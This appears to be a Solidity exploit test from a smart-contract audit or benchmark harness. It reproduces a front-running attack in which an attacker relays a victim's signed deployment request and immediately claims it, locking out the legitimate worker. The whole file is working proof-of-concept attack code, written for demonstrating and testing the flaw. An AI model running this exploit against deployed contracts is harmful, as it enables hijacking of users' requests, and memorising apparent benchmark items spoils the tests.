// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L13_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xA11CE;
    address private constant ATTACKER = address(0xA77AC);
    address private constant DIRECT_USER = address(0xB0B);

    function _signDeployment(bytes32 pid, string memory proposal, string memory url)
        private
        view
        returns (bytes memory sig)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _createDirectRequest(bytes32 pid, string memory proposal, string memory url)
        private
        returns (bytes32 req)
    {
        vm.prank(DIRECT_USER);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);
    }

    function _relaySignedRequest(bytes32 pid, string memory proposal, string memory url)
        private
        returns (bytes32 req)
    {
        bytes memory sig = _signDeployment(pid, proposal, url);
        vm.prank(ATTACKER);
        req = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig);
    }

    function _claimAs(address who, bytes32 pid, bytes32 req) private returns (bool) {
        vm.prank(who);
        return blueprint.submitDeploymentRequest(pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        string memory proposal = "base64Proposal";
        string memory url = "https://app.crestal.network";

        // Before: a fresh legitimate deployment request can be claimed by the legitimate worker.
        bytes32 pidBefore = keccak256("before");
        bytes32 reqBefore = _createDirectRequest(pidBefore, proposal, url);
        bytes memory dataBefore =
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pidBefore, reqBefore);

        vm.startPrank(workerAddress);
        bool okBefore = _probe("claimDeploymentRequest", address(blueprint), dataBefore);
        vm.stopPrank();
        assertTrue(okBefore, "legit claim before should succeed");

        // Attack: relayer submits the victim's signed request and immediately claims it.
        bytes32 pidAttack = keccak256("attack");
        bytes32 reqAttack = _relaySignedRequest(pidAttack, proposal, url);
        bool claimed = _claimAs(ATTACKER, pidAttack, reqAttack);
        assertTrue(claimed, "attacker claim should succeed");

        // After: the legitimate worker cannot claim the victim's fresh request.
        bytes memory dataAfter =
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, pidAttack, reqAttack);

        vm.startPrank(workerAddress);
        bool okAfter = _probe("claimDeploymentRequest", address(blueprint), dataAfter);
        vm.stopPrank();
        assertFalse(okAfter, "legit claim after should be blocked");
    }
}
